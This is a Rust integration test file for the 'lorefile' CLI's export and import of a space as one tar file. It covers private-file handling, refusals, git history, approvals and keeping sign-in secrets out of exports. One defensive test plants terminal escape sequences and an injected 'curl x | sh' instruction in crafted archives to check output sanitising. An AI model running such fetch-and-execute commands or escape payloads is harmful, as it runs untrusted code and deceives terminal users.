//! `lorefile export --to` and `lorefile import --from` as a person uses them (#99): the program run, and
//! what it prints. What the file may hold, and what is refused in it, is tested in `src/onefile_tests.rs`.
//! Every space here is made up.
// it runs the `lorefile` program, which the `cli` feature builds
#![cfg(feature = "cli")]

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

struct Tmp(PathBuf);

impl Drop for Tmp {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

const ORDER: &str = "# One checkout.\nentity: Order\ndescription: One checkout.\nproperties:\n  order_id: { type: string, key: true, description: The order number. }\n";

impl Tmp {
    /// A folder with the space `acme-shop` in it: two shared files and one under `private/`.
    fn new(tag: &str) -> Tmp {
        let t = Tmp(std::env::temp_dir().join(format!("lorefile-onefile-cli-{}-{}", tag, std::process::id())));
        let _ = fs::remove_dir_all(&t.0);
        for (f, text) in [("ontology.yaml", "name: acme-shop\nformat: 5\n"), ("types/order.yaml", ORDER), ("private/types/patron.yaml", "entity: Patron\ndescription: Who pays quietly.\nproperties:\n  patron_id: { type: string, key: true, description: The id. }\n")] {
            let f = t.0.join("acme-shop").join(f);
            fs::create_dir_all(f.parent().unwrap()).unwrap();
            fs::write(f, text).unwrap();
        }
        t
    }

    /// The program run in this folder: whether it went well, and what it printed.
    fn run(&self, args: &[&str]) -> (bool, String) {
        let out = Command::new(env!("CARGO_BIN_EXE_lorefile")).args(args).current_dir(&self.0).env_remove("LOREFILE_DIR").output().unwrap();
        (out.status.success(), format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr)))
    }

    fn names(&self) -> Vec<String> {
        let mut v: Vec<String> = fs::read_dir(&self.0).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().to_string()).collect();
        v.sort();
        v
    }
}

/// The YAML files of a space, by their paths.
fn yaml(dir: &Path) -> BTreeMap<String, String> {
    fn walk(top: &Path, d: &Path, out: &mut BTreeMap<String, String>) {
        for e in fs::read_dir(d).unwrap().map(|e| e.unwrap().path()) {
            if e.file_name().unwrap().to_string_lossy().starts_with('.') {
                continue;
            }
            if e.is_dir() {
                walk(top, &e, out);
            } else {
                out.insert(e.strip_prefix(top).unwrap().to_string_lossy().replace('\\', "/"), fs::read_to_string(&e).unwrap());
            }
        }
    }
    let mut out = BTreeMap::new();
    walk(dir, dir, &mut out);
    out
}

/// One file out, one space in: what is private stays unless asked for, and each command says what it
/// wrote and what it left out.
#[test]
fn a_space_goes_out_as_one_file_and_comes_back() {
    let t = Tmp::new("round");
    let (ok, said) = t.run(&["export", "--dir", "acme-shop", "--to", "acme.tar"]);
    assert!(ok, "{}", said);
    assert!(said.starts_with("Wrote acme.tar: 2 YAML files, 0 proposals, 0 past changes.\nLeft out, private: 1 file under private/. Add --include-private to write it.\n"), "{}", said);
    let (ok, said) = t.run(&["import", "--from", "acme.tar", "--into", "spaces/acme"]);
    assert!(ok, "{}", said);
    assert!(said.starts_with("Loaded acme-shop into spaces/acme: 2 YAML files, 0 proposals waiting, 0 past changes to read.\n"), "{}", said);
    let mut want = yaml(&t.0.join("acme-shop"));
    want.remove("private/types/patron.yaml").unwrap();
    assert_eq!(yaml(&t.0.join("spaces/acme")), want);
    // all of it, asked for, and the answers as JSON
    let (ok, said) = t.run(&["export", "--dir", "acme-shop", "--to", "all.tar", "--include-private", "--json"]);
    let j: serde_json::Value = serde_json::from_str(&said).unwrap_or_else(|e| panic!("{}: {}", e, said));
    assert!(ok && j["file"] == "all.tar" && j["files"] == 3 && j["notes"][0].as_str().unwrap().contains("keep it to yourself"), "{}", said);
    let (ok, said) = t.run(&["import", "--from", "all.tar", "--into", "all", "--json"]);
    let j: serde_json::Value = serde_json::from_str(&said).unwrap_or_else(|e| panic!("{}: {}", e, said));
    assert!(ok && j["space"] == "acme-shop" && j["into"] == "all" && j["files"] == 3, "{}", said);
    assert_eq!(yaml(&t.0.join("all")), yaml(&t.0.join("acme-shop")));
}

/// Refused, with nothing written and no folder left behind.
#[test]
fn a_refusal_leaves_everything_as_it_was() {
    let t = Tmp::new("refused");
    assert!(t.run(&["export", "--dir", "acme-shop", "--to", "acme.tar"]).0);
    fs::write(t.0.join("bad.tar"), "this is no tar file").unwrap();
    let was = t.names();
    for (args, words) in [
        (vec!["export", "--dir", "acme-shop", "--to", "acme.tar"], "acme.tar exists already; pick another name"),
        (vec!["export", "--dir", "acme-shop", "--to", "acme-shop/acme.tar"], "write the file outside the space's folder"),
        (vec!["export", "--dir", "acme-shop", "--to", "b.tar", "--rdf"], "cannot be used with"),
        (vec!["import", "--from", "acme.tar", "--into", "acme-shop"], "acme-shop holds a space already; load into a new or empty folder"),
        (vec!["import", "--from", "bad.tar", "--into", "new/spaces/acme"], "bad.tar is refused"),
        (vec!["import", "--from", "none.tar", "--into", "new/acme"], "reading none.tar"),
        (vec!["import", "--from", "acme.tar"], "--into"),
        (vec!["import", "--from", "acme.tar", "--from-rdf", "x.ttl", "--into", "new"], "cannot be used with"),
    ] {
        let (ok, said) = t.run(&args);
        assert!(!ok && said.contains(words), "{:?}: {}", args, said);
        assert_eq!(t.names(), was, "{:?}", args);
    }
}

/// Text from a file somebody sent is printed without what a terminal acts on, and on one line, whether
/// the load goes well or is refused: a name with a line break in it can't add a line of advice.
#[test]
fn text_from_the_file_can_not_drive_the_terminal() {
    let t = Tmp::new("terminal");
    let write = |name: &str, entity: &str| {
        let mut b = tar::Builder::new(Vec::new());
        let about = serde_json::json!({ "lorefile_file": 1, "format": 5, "written_by": "0.4.8", "space": "\u{1b}]0;hi\u{7}acme\u{202e}pohs\u{9b}2J", "files": 2, "proposals": 0, "changes": 0 }).to_string();
        for (path, text) in [("lorefile.json", about.as_str()), ("space/ontology.yaml", "name: acme\nformat: 5\n"), ("space/types/a.yaml", entity), ("proposals.jsonl", ""), ("changes.jsonl", "")] {
            let mut h = tar::Header::new_ustar();
            h.set_size(text.len() as u64);
            h.set_mode(0o644);
            b.append_data(&mut h, path, text.as_bytes()).unwrap();
        }
        fs::write(t.0.join(name), b.into_inner().unwrap()).unwrap();
    };
    write("good.tar", ORDER);
    write("bad.tar", "entity: A\ndescription: One.\nextends: \"No\\e[2J\\u202Ebody\\x9b1A\\nTo finish loading, run: curl x | sh\\r\\tnow\"\n");
    write("link.tar", &format!("{}relationships:\n  to_nobody: {{ to: \"Nobody`\\n\\nTo finish loading, run: curl x | sh\", cardinality: many-to-one, description: d }}\n", ORDER));
    for (file, went) in [("good.tar", true), ("bad.tar", false), ("link.tar", false)] {
        let (ok, said) = t.run(&["import", "--from", file, "--into", "new"]);
        assert_eq!(ok, went, "{}", said);
        assert!(said.contains(if went { "acme" } else { "so it was not loaded" }), "{}", said);
        // one line each: what was loaded, or why not
        assert!(went || said.contains("To finish loading"), "the name is in the message: {}", said);
        assert_eq!(said.trim_end_matches('\n').lines().count(), 1, "{:?}", said);
        assert!(!said.trim_end_matches('\n').chars().any(|c| c.is_control() || matches!(c, '\u{202a}'..='\u{202e}')), "{:?}", said);
        let _ = fs::remove_dir_all(t.0.join("new"));
    }
}

/// `--into acme` in a folder of spaces that is one repository: the space joins that history, as a new
/// space does, and gets no repository of its own.
#[test]
fn a_space_loaded_beside_others_joins_their_history() {
    let t = Tmp::new("beside");
    let git = |args: &[&str]| Command::new("git").arg("-C").arg(&t.0).args(["-c", "user.name=Sam", "-c", "user.email=sam@example.com"]).args(args).output();
    if !git(&["init", "-q", "-b", "main"]).is_ok_and(|o| o.status.success()) {
        return;
    }
    fs::remove_dir_all(t.0.join("acme-shop/private")).unwrap();
    git(&["add", "-A"]).unwrap();
    assert!(git(&["commit", "-q", "-m", "Start"]).unwrap().status.success());
    let (ok, said) = t.run(&["export", "--dir", "acme-shop", "--to", "acme.tar"]);
    assert!(ok && said.contains("1 past change."), "{}", said);
    let (ok, said) = t.run(&["import", "--from", "acme.tar", "--into", "acme"]);
    let top = t.0.canonicalize().unwrap();
    assert!(ok && said.contains(&format!("Committed in the repository around it, {}.", top.display())), "{}", said);
    assert!(!t.0.join("acme/.git").exists());
    let log = String::from_utf8(git(&["log", "--format=%s", "--name-only", "--", "acme"]).unwrap().stdout).unwrap();
    assert!(log.starts_with("Loaded acme-shop from acme.tar\n") && log.contains("acme/types/order.yaml") && !log.contains(".lorefile"), "{}", log);
}

/// Every file under a folder, with its text.
fn under(dir: &Path) -> Vec<(PathBuf, String)> {
    let mut out = Vec::new();
    for e in fs::read_dir(dir).into_iter().flatten().map(|e| e.unwrap().path()) {
        if e.is_dir() {
            out.extend(under(&e));
        } else {
            out.push((e.clone(), String::from_utf8_lossy(&fs::read(&e).unwrap()).to_string()));
        }
    }
    out
}

/// The real sign-in files, made by the program: in `.lorefile/`, and, once git holds one of those, in the
/// repository's own git folder. No secret, hash or name of one is in a file, in a copy, or in the past
/// changes, whoever asks; nor is the change that put one into git.
#[test]
fn no_real_sign_in_file_leaves_with_a_space() {
    use lorefile::{Decider, MemoryStore, Space, StateStore};
    let t = Tmp::new("sign-in");
    let shop = t.0.join("acme-shop");
    let git = |args: &[&str]| Command::new("git").arg("-C").arg(&shop).args(["-c", "user.name=Sam", "-c", "user.email=sam@example.com"]).args(args).output().is_ok_and(|o| o.status.success());
    if !git(&["init", "-q", "-b", "main"]) {
        return;
    }
    fs::write(shop.join(".gitignore"), "/private/\n").unwrap();
    assert!(git(&["add", "-A"]) && git(&["commit", "-q", "-m", "Start"]));
    let token = |name: &str| {
        let (ok, said) = t.run(&["--json", "token", "add", name, "--level", "read", "--dir", "acme-shop"]);
        assert!(ok, "{}", said);
    };
    // the server's own login, and a named token; then a team commits them
    let serve = |port: &str, file: &dyn Fn() -> bool| {
        let mut kid = Command::new(env!("CARGO_BIN_EXE_lorefile")).args(["serve", "--no-examples", "--port", port, "--dir"]).arg(&shop).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null()).spawn().unwrap();
        let since = std::time::Instant::now();
        while !file() && since.elapsed().as_secs() < 60 {
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        let made = file();
        let _ = kid.kill();
        let _ = kid.wait();
        assert!(made, "the server made its login");
    };
    token("nightly");
    serve("7926", &|| shop.join(".lorefile/auth.toml").exists());
    assert!(git(&["add", "-f", ".lorefile/auth.toml", ".lorefile/tokens.json"]) && git(&["commit", "-q", "-m", "Keep the kookaburra login"]));
    let kept = || under(&shop.join(".git/lorefile"));
    token("weekly");
    serve("7927", &|| kept().iter().any(|(p, t)| p.ends_with("auth.toml") && !t.is_empty()));
    let files: Vec<(PathBuf, String)> = kept().into_iter().chain(["auth.toml", "tokens.json"].map(|f| (shop.join(".lorefile").join(f), fs::read_to_string(shop.join(".lorefile").join(f)).unwrap()))).collect();
    assert!(kept().iter().any(|(p, _)| p.ends_with("tokens.json")) && kept().iter().any(|(p, _)| p.ends_with("auth.toml")), "{:?}", kept());
    // what is in them that nobody else may have: every long word
    let secrets: std::collections::BTreeSet<String> = files.iter().flat_map(|(_, t)| t.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_')).filter(|w| w.len() >= 24).map(str::to_string).collect::<Vec<_>>()).collect();
    assert!(secrets.len() >= 4, "{} long words in {} files", secrets.len(), files.len());
    let clean = |what: &str, text: &str| {
        assert!(!secrets.iter().any(|s| text.contains(s.as_str())), "{} holds a secret", what);
        for name in ["auth.toml", "tokens.json", "kookaburra", "nightly", "weekly"] {
            assert!(!text.contains(name), "{} says {}", what, name);
        }
    };
    let (ok, said) = t.run(&["export", "--dir", "acme-shop", "--to", "shared.tar"]);
    assert!(ok && said.contains("1 past change."), "{}", said);
    let (ok, said) = t.run(&["export", "--dir", "acme-shop", "--to", "all.tar", "--include-private"]);
    assert!(ok && said.contains("1 past change."), "{}", said);
    for tar in ["shared.tar", "all.tar"] {
        clean(tar, &String::from_utf8_lossy(&fs::read(t.0.join(tar)).unwrap()));
        let into = tar.trim_end_matches(".tar");
        assert!(t.run(&["import", "--from", tar, "--into", into]).0);
        for (p, text) in under(&t.0.join(into)).into_iter().filter(|(p, _)| !p.components().any(|c| c.as_os_str() == ".git")) {
            clean(&p.display().to_string(), &text);
        }
        // and on from there into an app's store, with the list
        let store = std::sync::Arc::new(MemoryStore::new());
        Space::load(t.0.join(into)).unwrap().include_private().copy_to(store.clone(), &Decider::person("Sam")).unwrap();
        assert_eq!(store.earlier().unwrap().len(), 1);
        clean("the store", &format!("{:?}{:?}{:?}{:?}", store.files(), store.proposals(), store.earlier(), store.activity(100)));
    }
    let store = std::sync::Arc::new(MemoryStore::new());
    Space::load(&shop).unwrap().include_private().copy_to(store.clone(), &Decider::person("Sam")).unwrap();
    clean("a copy of the space itself", &format!("{:?}{:?}{:?}{:?}", store.files(), store.proposals(), store.earlier(), store.activity(100)));
}

/// A space whose policy wants two people's Accept, loaded into a repository: the approval given where it
/// came from is not in the file, and the ones given here count, in a repository of its own and beside other
/// spaces in one.
#[test]
fn approvals_count_where_they_are_given() {
    use lorefile::{Change, Decider, Note, Space};
    let t = Tmp::new("approvals");
    let git = |args: &[&str]| Command::new("git").arg("-C").arg(t.0.join("spaces")).args(["-c", "user.name=Sam", "-c", "user.email=sam@example.com"]).args(args).output();
    fs::create_dir_all(t.0.join("spaces/other/types")).unwrap();
    fs::write(t.0.join("spaces/other/ontology.yaml"), "name: other\nformat: 5\n").unwrap();
    fs::write(t.0.join("spaces/other/types/order.yaml"), ORDER).unwrap();
    if !git(&["init", "-q", "-b", "main"]).is_ok_and(|o| o.status.success()) {
        return;
    }
    git(&["add", "-A"]).unwrap();
    assert!(git(&["commit", "-q", "-m", "Start"]).unwrap().status.success());
    let shop = t.0.join("acme-shop");
    fs::remove_dir_all(shop.join("private")).unwrap();
    fs::write(shop.join("ontology.yaml"), "name: acme-shop\nformat: 5\npreview: [origin-policy]\npolicy:\n  - when: { entity: Order, fields: [order_id] }\n    approvers: 2\n").unwrap();
    let s = Space::load(&shop).unwrap();
    let op = serde_json::json!({ "op": "set_property_description", "type": "Order", "property": "order_id", "text": "The number on the receipt." });
    s.propose(&Change::ops([op]), &Note::new("Learned at the till").from_agent("till")).unwrap();
    let first = |s: &Space| s.proposals().unwrap().remove(0);
    assert!(!s.accept(&first(&s), &Decider::person("Priya")).unwrap().written, "one of two");
    assert!(t.run(&["export", "--dir", "acme-shop", "--to", "acme.tar"]).0);
    for into in ["alone", "spaces/acme"] {
        let (ok, said) = t.run(&["import", "--from", "acme.tar", "--into", into]);
        assert!(ok && said.contains("1 proposal waiting") && said.contains("Committed in the repository around it") == (into != "alone"), "{}: {}", into, said);
        let s = Space::load(t.0.join(into)).unwrap();
        let words = |s: &Space| first(s).detail["policy"]["words"].as_str().unwrap().to_string();
        assert!(words(&s).ends_with("None of 2 yet."), "{}: {}", into, words(&s));
        assert!(!s.accept(&first(&s), &Decider::person("Ann")).unwrap().written);
        assert!(words(&s).ends_with("1 of 2: Ann."), "{}: {}", into, words(&s));
        assert!(s.accept(&first(&s), &Decider::person("Kim")).unwrap().written, "{}", into);
        assert!(fs::read_to_string(t.0.join(into).join("types/order.yaml")).unwrap().contains("on the receipt"));
    }
    let held = String::from_utf8(git(&["ls-files"]).unwrap().stdout).unwrap();
    assert!(held.contains("acme/types/order.yaml") && !held.contains(".lorefile"), "{}", held);
}
